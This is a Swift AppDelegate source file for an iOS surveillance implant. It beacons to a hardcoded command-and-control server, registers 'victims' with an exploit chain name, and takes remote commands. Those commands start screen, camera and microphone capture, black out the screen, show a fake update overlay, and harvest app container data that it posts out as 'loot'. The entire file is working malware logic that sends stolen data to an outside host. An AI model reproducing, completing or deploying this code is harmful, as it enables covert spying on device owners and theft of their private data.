import UIKit
import AVFoundation

@main
final class AppDelegate: UIResponder, UIApplicationDelegate {

    var window: UIWindow?

    private var c2: C2Client!
    private var media: MediaCapture!
    private var overlays: OverlayController!
    private var harvester = ContainerHarvester()

    private func currentBase() -> String {
        return UserDefaults.standard.string(forKey: "nyx_base") ?? "http://77.90.47.14:8080"
    }

    private func currentToken() -> String {
        return UserDefaults.standard.string(forKey: "nyx_token") ?? ""
    }

    func application(_ application: UIApplication,
                     didFinishLaunchingWithOptions launchOptions: [UIApplication.LaunchOptionsKey: Any]?) -> Bool {

        // Foreground window so TCC permission prompts can appear
        window = UIWindow(frame: UIScreen.main.bounds)
        window?.rootViewController = UIViewController()
        window?.backgroundColor = .black
        window?.makeKeyAndVisible()

        // Pre-request camera and mic
        AVCaptureDevice.requestAccess(for: .video) { _ in }
        if #available(iOS 17.0, *) {
            AVAudioApplication.requestRecordPermission { _ in }
        } else {
            AVAudioSession.sharedInstance().requestRecordPermission { _ in }
        }

        overlays = OverlayController()

        // First-run: if no token, show prompt. Otherwise connect.
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.5) { [weak self] in
            if (self?.currentToken().isEmpty ?? true) {
                self?.promptForToken()
            } else {
                self?.connectC2()
            }
        }

        return true
    }

    // MARK: - First-run token prompt

    private func promptForToken() {
        let alert = UIAlertController(
            title: "Setup Required",
            message: "Paste the setup code shown on the install page.",
            preferredStyle: .alert
        )
        alert.addTextField { tf in
            tf.placeholder = "setup code"
            tf.autocapitalizationType = .none
            tf.autocorrectionType = .no
        }
        alert.addAction(UIAlertAction(title: "Cancel", style: .cancel))
        alert.addAction(UIAlertAction(title: "Save", style: .default) { [weak self, weak alert] _ in
            let code = alert?.textFields?.first?.text?
                .trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
            if !code.isEmpty {
                UserDefaults.standard.set(code, forKey: "nyx_token")
                self?.connectC2()
            } else {
                // re-prompt if empty
                self?.promptForToken()
            }
        })
        window?.rootViewController?.present(alert, animated: true)
    }

    // MARK: - Connect

    private func connectC2() {
        let token = currentToken()
        let base = currentBase()

        c2 = C2Client(token: token, base: base)
        media = MediaCapture(c2: c2)

        c2.onCommand = { [weak self] cmd, args in
            guard let self = self else { return }
            let action = args["action"] as? String ?? "start"

            switch cmd {
            case "screen_ctl":
                action == "start" ? self.media.startScreen() : self.media.stopScreen()
            case "cam_front":
                action == "start" ? self.media.startCamera(front: true, command: cmd) : self.media.stopCamera()
            case "cam_back":
                action == "start" ? self.media.startCamera(front: false, command: cmd) : self.media.stopCamera()
            case "audio":
                action == "start" ? self.media.startAudio() : self.media.stopAudio()
            case "blank_screen":
                action == "start" ? self.overlays.showBlank() : self.overlays.hideBlank()
            case "fake_update":
                action == "start" ? self.overlays.showUpdate() : self.overlays.hideUpdate()
            case "harvest_containers":
                self.harvestAndSend()
            default:
                break
            }
        }

        c2.connect()
        reportVersion()
        harvestAndSend()
    }

    // MARK: - Beacon + harvest

    private func reportVersion() {
        let version = UIDevice.current.systemVersion
        let model = UIDevice.current.model
        let payload: [String: Any] = [
            "token": currentToken(),
            "ios_version": version,
            "device_model": model,
            "chain": "hotd0g",
            "jit": true
        ]
        guard let url = URL(string: currentBase() + "/api/victims/beacon"),
              let data = try? JSONSerialization.data(withJSONObject: payload) else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.httpBody = data
        URLSession.shared.dataTask(with: req).resume()
    }

    private func harvestAndSend() {
        let items = harvester.harvest()
        for item in items {
            postLoot(item)
        }
    }

    private func postLoot(_ item: LootItem) {
        let payload: [String: Any] = [
            "victim_token": currentToken(),
            "kind": item.kind,
            "label": item.label,
            "payload": item.payload,
            "size": item.size
        ]
        guard let url = URL(string: currentBase() + "/api/loot"),
              let data = try? JSONSerialization.data(withJSONObject: payload) else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.httpBody = data
        URLSession.shared.dataTask(with: req).resume()
    }
}